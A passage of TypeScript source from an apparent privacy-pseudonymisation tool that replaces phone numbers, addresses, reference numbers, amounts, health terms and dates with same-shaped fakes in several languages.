  // "1234-5678-9012" seals to a fake spaced the same way, and restores to the spaces the user typed
  if (type && (DIGITISH.includes(type) || ID_LIKE.includes(type)) && occ !== from) {
    const slots = occ.match(/[A-Za-z0-9]/g)?.length ?? 0;
    const chars = to.replace(/[^A-Za-z0-9]/g, '');
    if (slots === chars.length && slots === from.replace(/[^A-Za-z0-9]/g, '').length) return groupLike(occ, chars);
  }
  if (occ === from || !/\p{L}/u.test(occ)) return to;
  if (occ.length > 2 && occ === occ.toUpperCase()) return to.toUpperCase();
  if (occ === occ.toLowerCase()) return to.toLowerCase();
  if (/^\p{Lu}/u.test(occ) && /^\p{Ll}/u.test(from)) return to.charAt(0).toUpperCase() + to.slice(1);
  return to;
}

function groupLike(original: string, compactNew: string): string {
  // keep the original spacing pattern
  let i = 0;
  return original.replace(/[A-Za-z0-9]/g, () => compactNew[i++] ?? '');
}

function fakePhone(real: string): string {
  const spelled = /[a-zé]/i.test(real);
  if (spelled) return `06 ${randDigits(2)} ${randDigits(2)} ${randDigits(2)} ${randDigits(2)}`;
  // keep country prefix and first national digit, randomise the rest, keep separators
  const m = real.match(/^(\+\d{1,3}|00\d{1,3}|0)?([\s.-]?\(?\d)/);
  const keep = m ? m[0].length : 0;
  const head = real.slice(0, keep);
  const tail = real.slice(keep).replace(/\d/g, () => String(rnd(10)));
  return head + tail;
}

/** Every letter and digit swapped for a DIFFERENT one of the same kind: the guaranteed-not-the-real fallback. */
export function forceDifferent(real: string): string {
  const out = real.replace(/[A-Za-z0-9]/g, (c) => {
    if (/\d/.test(c)) return String((+c + 1 + rnd(9)) % 10);
    return otherLetter(c);
  });
  return out === real ? `${real} [redacted]` : out;
}

// ---------- addresses: same shape as the real one (a ZIP stays a ZIP, a US street stays a US street) ----------
const US_PLACES: [string, string, string][] = [
  ['Springfield', 'IL', '62704'], ['Riverside', 'CA', '92501'], ['Franklin', 'TN', '37064'],
  ['Fairview', 'OR', '97024'], ['Madison', 'WI', '53703'], ['Georgetown', 'TX', '78626'],
];
const EN_STREET_NAMES = ['Maple', 'Oak', 'Cedar', 'Willow', 'Elm', 'Birch', 'Chestnut', 'Highland', 'Lakeview', 'Hillcrest'];
const UK_TOWNS = ['Ashford', 'Kingston', 'Newport', 'Richmond', 'Bedford', 'Hexham'];
const EU_TOWNS = ['Lyon', 'Nantes', 'Rennes', 'Lille', 'Dijon', 'Annecy'];
const STREET_TYPE =
  /^(\d{1,5}[A-Za-z]?(?:-\d{1,5})?)\s+(.+?)\s+(Street|St|Road|Rd|Avenue|Ave|Lane|Ln|Drive|Dr|Boulevard|Blvd|Court|Ct|Place|Pl|Terrace|Way|Close|Crescent|Square|Sq|Parkway|Pkwy|Highway|Hwy|Row|Mews|Gardens|Grove|Hill|Park|Walk|Circle|Cir|Trail|Plaza)\b(.*)$/;
const digitsLike = (s: string) => s.replace(/\d+/g, (run) => String(1 + rnd(9)) + randDigits(run.length - 1));
const lettersLike = (s: string) => s.replace(/[A-Z]/g, () => UPPER[rnd(26)]);

export function fakeAddress(real: string): string {
  const t = real.trim();
  // ZIP / PIN / postcode on its own: "560001", "60201-1234"
  if (/^\d{4,6}(?:-\d{4})?$/.test(t)) return digitsLike(t);
  // "Evanston, IL 60201" or "IL 60201"
  let m = t.match(/^(?:(.+?),\s*)?[A-Z]{2}\s+\d{5}(-\d{4})?$/);
  if (m) {
    const [city, st, zip] = pick(US_PLACES.filter(([c]) => c !== m![1]));
    return `${m[1] ? city + ', ' : ''}${st} ${zip}${m[2] ? '-' + randDigits(4) : ''}`;
  }
  // UK postcode, optionally after a town: "Leeds LS6 2HQ", "LS6 2HQ"
  m = t.match(/^(?:(\p{Lu}[\p{L} -]*?),?\s+)?([A-Z]{1,2}\d[A-Z\d]? ?\d[A-Z]{2})$/u);
  if (m) return `${m[1] ? pick(UK_TOWNS.filter((x) => x !== m![1])) + ' ' : ''}${lettersLike(digitsLike(m[2]))}`;
  // 5-digit postcode + town: "75008 Paris", "D-10115 Berlin"
  m = t.match(/^((?:[A-Z]{1,2}-)?)\d{5}\s+\p{Lu}/u);
  if (m) return `${m[1]}${String(1 + rnd(9))}${randDigits(4)} ${pick(EU_TOWNS.filter((x) => !t.includes(x)))}`;
  // English order: "1842 Maple Avenue, Apt 3B", "221B Baker Street"
  m = t.match(STREET_TYPE);
  if (m) return `${digitsLike(m[1])} ${pick(EN_STREET_NAMES.filter((x) => x !== m![2]))} ${m[3]}${digitsLike(m[4])}`;
  return `${1 + rnd(98)} ${pick(STREETS)}, ${pick(TOWNS)}`;
}

// ---------- reference numbers, amounts, health terms ----------
/** "INV-2026-0042" -> "INV-8317-0596": the letter prefix and separators stay, the rest is redrawn. */
export function fakeReference(real: string): string {
  // a handle ("tw_erica551", "katherine53", "a.dupont") is made of words: they are personal, swap them
  // for other names; digits and separators keep their shape
  if (/\p{Ll}{3}/u.test(real) && !/\s/.test(real)) {
    return real.replace(/\p{L}+|\d+/gu, (run) => {
      if (/^\d+$/.test(run)) return [...run].map((d, i) => (i === 0 && d !== '0' ? String(1 + rnd(9)) : String(rnd(10)))).join('');
      if (run.length < 3) return run.replace(/\p{Lu}/gu, () => UPPER[rnd(26)]).replace(/\p{Ll}/gu, () => LOWER[rnd(26)]);
      const c: Culture = pick(['MA', 'FR', 'EN']);
      const word = stripAccents(pick(rnd(2) ? LAST_NAMES[c] : FIRST_NAMES[c][pick(['m', 'f'] as Gender[])])).replace(/[^A-Za-z]/g, '').toLowerCase();
      return /^\p{Lu}/u.test(run) ? word.charAt(0).toUpperCase() + word.slice(1) : word;
    });
  }
  // a code prefix ("INV", "MRN", "EMP") says what the number is: keep it; anything else is redrawn
  const prefix = real.match(/^[A-Z]+(?=[^A-Za-z])/)?.[0] ?? '';
  const body = real.slice(prefix.length).replace(/\d+|[A-Z]|[a-z]/g, (run) => {
    if (/[A-Z]/.test(run)) return UPPER[rnd(26)];
    if (/[a-z]/.test(run)) return LOWER[rnd(26)];
    // keep zero-padding ("00417" stays 5 digits starting with 0) so the shape looks right
    return [...run].map((d, i) => (i === 0 ? (d === '0' ? '0' : String(1 + rnd(9))) : String(rnd(10)))).join('');
  });
  return prefix + body;
}

/** "€45,000" -> "€71,000", "1 250 000 MAD" -> "3 480 000 MAD": same currency, format and magnitude; the significant digits are redrawn. */
export function fakeAmount(real: string): string {
  const digits = (real.match(/\d/g) ?? []).join('');
  const sig = digits.replace(/0+$/, '');
  if (!sig) return forceDifferent(real);
  let next = sig;
  for (let i = 0; i < 20 && next === sig; i++) next = String(1 + rnd(9)) + randDigits(sig.length - 1);
  if (next === sig) return forceDifferent(real);
  let i = 0;
  return real.replace(/\d/g, () => (i < next.length ? next[i++] : (i++, '0')));
}

type HealthLang = 'en' | 'fr' | 'de' | 'es' | 'nl' | 'it';
type HealthPool = Partial<Record<HealthLang, string[]>> & { en: string[] };
const HEALTH_FAKES: Record<'leave' | 'condition' | 'medication', HealthPool> = {
  // A health absence becomes a NEUTRAL, singular absence: "this person is ill" does not leave,
  // and the AI does not answer a sick employee with "enjoy your holiday" either.
  leave: {
    en: ['leave of absence', 'extended leave', 'special leave', 'authorised absence'],
    fr: ['absence prolongée', 'congé exceptionnel', 'absence autorisée', 'congé spécial'],
    de: ['Sonderurlaub', 'Freistellung', 'Abwesenheit'],
    es: ['permiso especial', 'ausencia justificada', 'excedencia'],
    nl: ['buitengewoon verlof', 'afwezigheid', 'bijzonder verlof'],
    it: ['assenza giustificata', 'permesso speciale', 'aspettativa'],
  },
  condition: {
    en: ['seasonal allergies', 'tendinitis', 'sinusitis', 'eczema', 'gastritis', 'tonsillitis', 'lower back pain', 'plantar fasciitis'],
    fr: ['allergie saisonnière', 'tendinite', 'sinusite', 'eczéma', 'gastrite', 'angine', 'lombalgie', 'entorse'],
  },
  medication: {
    en: ['ibuprofen', 'paracetamol', 'cetirizine', 'omeprazole', 'loratadine', 'amoxicillin'],
    fr: ['ibuprofène', 'paracétamol', 'cétirizine', 'oméprazole', 'amoxicilline'],
  },
};
const HEALTH_ACRONYM_FAKES = ['IBS', 'GERD', 'RSI', 'TMJ', 'URTI'];
const LEAVE_WORDS =
  /leave|sick|note\b|certificat|occupational|phased return|FMLA|disability|workers|arrêt|congé|mi-temps|accident du travail|maladie professionnelle|médecine du travail|carte vitale|affection longue|krank|arbeitsunfähig|baja|ziek|arbeidsongeschikt|malattia/i;
const MEDICATION_WORDS =
  /metformin|lisinopril|amlodipine|atorvastatin|sertraline|fluoxetine|citalopram|venlafaxine|levothyroxine|warfarin|methotrexate|salbutamol|albuterol|prednisone|oxycodone|methadone|buprenorphine|insulin|antidepress|antiretro|antirétro/i;
const FRENCH_HEALTH =
  /[éèêàçûôî]|\b(?:arrêt|congé|maladie|certificat|asthme|tumeur|grossesse|enceinte|trouble|crises?|handicap|dialyse|insuffisance|sclérose|chirurgie|hernie|insuline|infarctus|douleurs?|carte vitale|mi-temps|affection)\b/i;

function healthLang(t: string): HealthLang {
  if (/krank|arbeitsunfähig/i.test(t)) return 'de';
  if (/baja/i.test(t)) return 'es';
  if (/ziek|arbeidsongeschikt/i.test(t)) return 'nl';
  if (/certificato|malattia/i.test(t)) return 'it';
  return FRENCH_HEALTH.test(t) ? 'fr' : 'en';
}

/** "arrêt maladie" -> "congé parental", "diabetes" -> "tendinitis", "HIV" -> "GERD": same language and role in the sentence, different fact. */
export function fakeHealth(real: string): string {
  const t = real.trim();
  const notReal = (xs: string[]) => xs.filter((x) => x.toLowerCase() !== t.toLowerCase());
  if (/^[A-Z]{2,5}$/.test(t)) return pick(notReal(HEALTH_ACRONYM_FAKES));
  const pool = HEALTH_FAKES[LEAVE_WORDS.test(t) ? 'leave' : MEDICATION_WORDS.test(t) ? 'medication' : 'condition'];
  const fake = pick(notReal(pool[healthLang(t)] ?? pool.en));
  return /^\p{Lu}/u.test(t) && t !== t.toUpperCase() ? fake[0].toUpperCase() + fake.slice(1) : fake;
}

// ---------- written dates: "15 mars 2026", "March 5, 2026", "14. März 1985", "10 januari 2026" ----------
const MONTH_NAMES: Record<string, string[]> = {
  en: ['January', 'February', 'March', 'April', 'May', 'June', 'July', 'August', 'September', 'October', 'November', 'December'],
  fr: ['janvier', 'février', 'mars', 'avril', 'mai', 'juin', 'juillet', 'août', 'septembre', 'octobre', 'novembre', 'décembre'],
  de: ['Januar', 'Februar', 'März', 'April', 'Mai', 'Juni', 'Juli', 'August', 'September', 'Oktober', 'November', 'Dezember'],
  es: ['enero', 'febrero', 'marzo', 'abril', 'mayo', 'junio', 'julio', 'agosto', 'septiembre', 'octubre', 'noviembre', 'diciembre'],
  nl: ['januari', 'februari', 'maart', 'april', 'mei', 'juni', 'juli', 'augustus', 'september', 'oktober', 'november', 'december'],
};
const EN_ABBR = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];

/** Month word -> index and a writer for another month in the same style (language, abbreviation, case). */
function parseMonth(word: string, germanHint: boolean): { idx: number; write: (i: number) => string } | null {
  const w = word.toLowerCase();
  const recase = (name: string) =>
    word.length > 1 && word === word.toUpperCase() ? name.toUpperCase() : /^\p{Lu}/u.test(word) ? name[0].toUpperCase() + name.slice(1) : name.toLowerCase();
  const order = germanHint ? ['de', 'en', 'fr', 'es', 'nl'] : ['en', 'fr', 'de', 'es', 'nl'];
  // exact spelling first ("Mai" is German, "mai" French), then any case
  for (const exact of [true, false])
    for (const lang of order) {
      const idx = MONTH_NAMES[lang].findIndex((n) => (exact ? n === word : n.toLowerCase() === w));
      if (idx !== -1) return { idx, write: (i) => recase(MONTH_NAMES[lang][i]) };
    }
  const ab = w === 'sept' ? 8 : EN_ABBR.findIndex((a) => a.toLowerCase() === w);
  if (ab !== -1) return { idx: ab, write: (i) => recase(w === 'sept' && i === 8 ? 'Sept' : EN_ABBR[i]) };
  return null;
}

const ordinal = (n: number) => {
  const t = n % 100;
  return t >= 11 && t <= 13 ? 'th' : (['th', 'st', 'nd', 'rd'][n % 10] ?? 'th');
};

function shiftWrittenDate(s: string, days: number): string | null {
  const shift = (y: number, mi: number, d: number) => {
    const x = new Date(Date.UTC(y, mi, d));
    if (isNaN(x.getTime()) || x.getUTCDate() !== d) return null; // "31 February" is not a date
    x.setUTCDate(x.getUTCDate() + days);
    return x;
  };
  const day = (orig: string, suffix: string | undefined, n: number) => {
    const base = orig.length === 2 && orig[0] === '0' ? String(n).padStart(2, '0') : String(n);
    if (!suffix) return base;
    if (suffix.toLowerCase() === 'er') return n === 1 ? base + suffix : base; // French "1er", "2 mars"
    if (/^(e|ème|eme)$/i.test(suffix)) return n === 1 ? base + 'er' : base + suffix; // "17e" -> "3e", "1er"
    return base + (suffix === suffix.toUpperCase() ? ordinal(n).toUpperCase() : ordinal(n));
  };
  // 15 mars 2026 · 1er mars 2026 · 14. März 1985 · 5th of May, 2026 · 15 de marzo de 2026
  let m = s.match(/^(\d{1,2})(st|nd|rd|th|er|ème|eme|e)?(\.?\s+(?:of\s+|de\s+)?)(\p{L}+)(\.?,?\s+(?:de\s+)?)(\d{4})$/iu);
  if (m) {
    const mon = parseMonth(m[4], m[3].startsWith('.'));
    const x = mon && shift(+m[6], mon.idx, +m[1]);
    if (!mon || !x) return null;
    return day(m[1], m[2], x.getUTCDate()) + m[3] + mon.write(x.getUTCMonth()) + m[5] + x.getUTCFullYear();
  }
  // March 5, 2026 · Sept. 5th 2026
  m = s.match(/^(\p{L}+)(\.?\s+)(\d{1,2})(st|nd|rd|th|er)?(,?\s+)(\d{4})$/iu);
  if (m) {
    const mon = parseMonth(m[1], false);
    const x = mon && shift(+m[6], mon.idx, +m[3]);
    if (!mon || !x) return null;
    return mon.write(x.getUTCMonth()) + m[2] + day(m[3], m[4], x.getUTCDate()) + m[5] + x.getUTCFullYear();
  }
  // 1st July · 15 mars · 5th of May (no year): shifted inside a leap year, so "29 February" is still a day
  m = s.match(/^(\d{1,2})(st|nd|rd|th|er|ème|eme|e)?(\.?\s+(?:of\s+)?)(\p{L}+)$/iu);
  if (m) {
    const mon = parseMonth(m[4], m[3].startsWith('.'));
    const x = mon && shift(2000, mon.idx, +m[1]);
    if (!mon || !x) return null;
    return day(m[1], m[2], x.getUTCDate()) + m[3] + mon.write(x.getUTCMonth());
  }
  // July 4th · Sept. 5
  m = s.match(/^(\p{L}+)(\.?\s+)(\d{1,2})(st|nd|rd|th|er)?$/iu);
  if (m) {
    const mon = parseMonth(m[1], false);
    const x = mon && shift(2000, mon.idx, +m[3]);
    if (!mon || !x) return null;
    return mon.write(x.getUTCMonth()) + m[2] + day(m[3], m[4], x.getUTCDate());
  }
  // March 2026, July, 2020, décembre/44 (no day): shift from mid-month so the month moves with the session offset
  m = s.match(/^(\p{L}+)(\.?,?\s+|\/)(\d{4}|\d{2})$/u);
  if (m && (m[3].length === 4 || m[2] === '/')) {
    const short = m[3].length === 2;
    const mon = parseMonth(m[1], false);
    const x = mon && shift(short ? 1900 + +m[3] : +m[3], mon.idx, 15);
    if (!mon || !x) return null;
    return mon.write(x.getUTCMonth()) + m[2] + (short ? String(x.getUTCFullYear()).slice(2) : x.getUTCFullYear());
  }
  return null;
}

export function shiftDate(s: string, days: number): string | null {
  let d: Date, fmt: (d: Date) => string;
  const pad = (n: number) => String(n).padStart(2, '0');
  let m = s.match(/^(\d{4})-(\d{2})-(\d{2})$/);
  if (m) {
    d = new Date(Date.UTC(+m[1], +m[2] - 1, +m[3]));
    fmt = (x) => `${x.getUTCFullYear()}-${pad(x.getUTCMonth() + 1)}-${pad(x.getUTCDate())}`;
  } else if ((m = s.match(/^(\d{1,2})([/.-])(\d{1,2})\2(\d{2,4})$/))) {
    const [, a, sep, b, y] = m;
    const year = y.length === 2 ? 2000 + +y : +y;
    const dayFirst = +b <= 12 || +a > 12 ? +a > 12 || +b <= 12 : false; // D/M/Y unless impossible
    const day = dayFirst ? +a : +b;
    const mon = dayFirst ? +b : +a;
    d = new Date(Date.UTC(year, mon - 1, day));
    fmt = (x) => {
      const dd = pad(x.getUTCDate());
      const mm = pad(x.getUTCMonth() + 1);
      const yy = y.length === 2 ? String(x.getUTCFullYear()).slice(2) : String(x.getUTCFullYear());
      return dayFirst ? `${dd}${sep}${mm}${sep}${yy}` : `${mm}${sep}${dd}${sep}${yy}`;
    };
  } else return shiftWrittenDate(s.trim(), days);
  if (isNaN(d.getTime())) return null;
  d.setUTCDate(d.getUTCDate() + days);
  return fmt(d);
}
